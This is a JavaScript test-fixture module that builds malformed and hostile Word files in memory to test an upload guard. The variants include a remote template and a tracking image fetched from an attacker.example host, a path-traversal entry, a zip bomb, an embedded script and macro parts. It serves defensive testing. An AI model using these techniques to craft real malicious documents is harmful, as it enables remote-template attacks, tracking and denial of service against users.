// Word files for the upload guard's tests, built in memory so no harmful sample is ever
// committed or written to disk. Each builder returns a Uint8Array.
//
//   cleanDocx()            a small, valid .docx the guard must accept
//   docmContentType()      the main part declared as macro-enabled (.docm)
//   vbaProject()           word/vbaProject.bin (a macro project)
//   oleEmbedding()         word/embeddings/oleObject1.bin
//   activeX()              word/activeX/activeX1.xml
//   externalImage()        a picture linked from the web (TargetMode="External"), no hyperlink
//   remoteTemplate()       attachedTemplate pointing to http://
//   altChunk()             a w:altChunk in the body
//   customXmlScript()      a customXml item carrying a script
//   oversized()            an 11 MB file
//   tooManyEntries()       501 entries
//   zipBomb()              a ~1 KB entry that expands to 200 KB (ratio about 200)
//   pathTraversal()        an entry named ../evil.xml
//   pngRenamed()           a PNG picture with a .docx name
const { zipSync, strToU8 } = require("fflate");

const MAIN = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml";
const W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main";
const R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";

function contentTypes(mainType = MAIN, extra = "") {
  return (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
    '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
    '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
    '<Default Extension="xml" ContentType="application/xml"/>' +
    `<Override PartName="/word/document.xml" ContentType="${mainType}"/>` +
    extra +
    "</Types>"
  );
}

function rels(list) {
  return (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
    list.join("") +
    "</Relationships>"
  );
}

const ROOT_RELS = rels([
  `<Relationship Id="rId1" Type="${R}/officeDocument" Target="word/document.xml"/>`,
]);

function documentXml(body = '<w:p><w:r><w:t>{{student.name}}</w:t></w:r></w:p>') {
  return (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
    `<w:document xmlns:w="${W}" xmlns:r="${R}"><w:body>${body}</w:body></w:document>`
  );
}

/** The parts of a clean document, as name -> string or Uint8Array (or [data, options]). */
function baseParts() {
  return {
    "[Content_Types].xml": contentTypes(),
    "_rels/.rels": ROOT_RELS,
    "word/document.xml": documentXml(),
    "word/_rels/document.xml.rels": rels([]),
  };
}

function build(parts) {
  const files = {};
  for (const [name, value] of Object.entries(parts)) {
    if (Array.isArray(value)) files[name] = [typeof value[0] === "string" ? strToU8(value[0]) : value[0], value[1]];
    else files[name] = typeof value === "string" ? strToU8(value) : value;
  }
  return zipSync(files);
}

const with_ = (changes) => build({ ...baseParts(), ...changes });

/** Deterministic bytes that do not compress. */
function noise(length, seed = 1) {
  const out = new Uint8Array(length);
  let x = seed >>> 0 || 1;
  for (let i = 0; i < length; i++) {
    x ^= x << 13;
    x ^= x >>> 17;
    x ^= x << 5;
    out[i] = x & 0xff;
  }
  return out;
}

module.exports = {
  cleanDocx: () => build(baseParts()),

  docmContentType: () =>
    with_({ "[Content_Types].xml": contentTypes("application/vnd.ms-word.document.macroEnabled.main+xml") }),

  vbaProject: () => with_({ "word/vbaProject.bin": noise(256, 2) }),

  oleEmbedding: () => with_({ "word/embeddings/oleObject1.bin": noise(256, 3) }),

  activeX: () =>
    with_({
      "word/activeX/activeX1.xml":
        '<?xml version="1.0" encoding="UTF-8"?><ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX" ax:classid="{8BD21D40-EC42-11CE-9E0D-00AA006002F3}"/>',
    }),

  externalImage: () =>
    with_({
      "word/_rels/document.xml.rels": rels([
        `<Relationship Id="rId5" Type="${R}/image" Target="http://attacker.example/pixel.png" TargetMode="External"/>`,
      ]),
    }),

  remoteTemplate: () =>
    with_({
      "word/settings.xml": `<?xml version="1.0" encoding="UTF-8"?><w:settings xmlns:w="${W}" xmlns:r="${R}"><w:attachedTemplate r:id="rId1"/></w:settings>`,
      "word/_rels/settings.xml.rels": rels([
        `<Relationship Id="rId1" Type="${R}/attachedTemplate" Target="http://attacker.example/template.dotm" TargetMode="External"/>`,
      ]),
    }),

  altChunk: () =>
    with_({
      "word/document.xml": documentXml('<w:altChunk r:id="rId9"/><w:p/>'),
      "word/afchunk.mht": "MIME-Version: 1.0\r\n\r\n<html><body>hidden</body></html>",
    }),

  customXmlScript: () =>
    with_({
      "customXml/item1.xml": '<?xml version="1.0"?><root><script>alert(1)</script></root>',
    }),

  oversized: () => with_({ "word/media/filler.bin.txt": [noise(11 * 1024 * 1024, 4), { level: 0 }] }),

  tooManyEntries: () => {
    const parts = baseParts();
    const need = 501 - Object.keys(parts).length;
    for (let i = 0; i < need; i++) parts[`word/glossary/part${i}.xml`] = "<x/>";
    return build(parts);
  },

  zipBomb: () => {
    // About 670 bytes that do not compress, then zeros: ~1 KB compressed, 200 KB expanded.
    const data = new Uint8Array(200 * 1024);
    data.set(noise(670, 5));
    return with_({ "word/styles.xml": data });
  },

  pathTraversal: () => with_({ "../evil.xml": "<evil/>" }),

  pngRenamed: () => {
    const png = new Uint8Array(64);
    png.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    return png;
  },
};
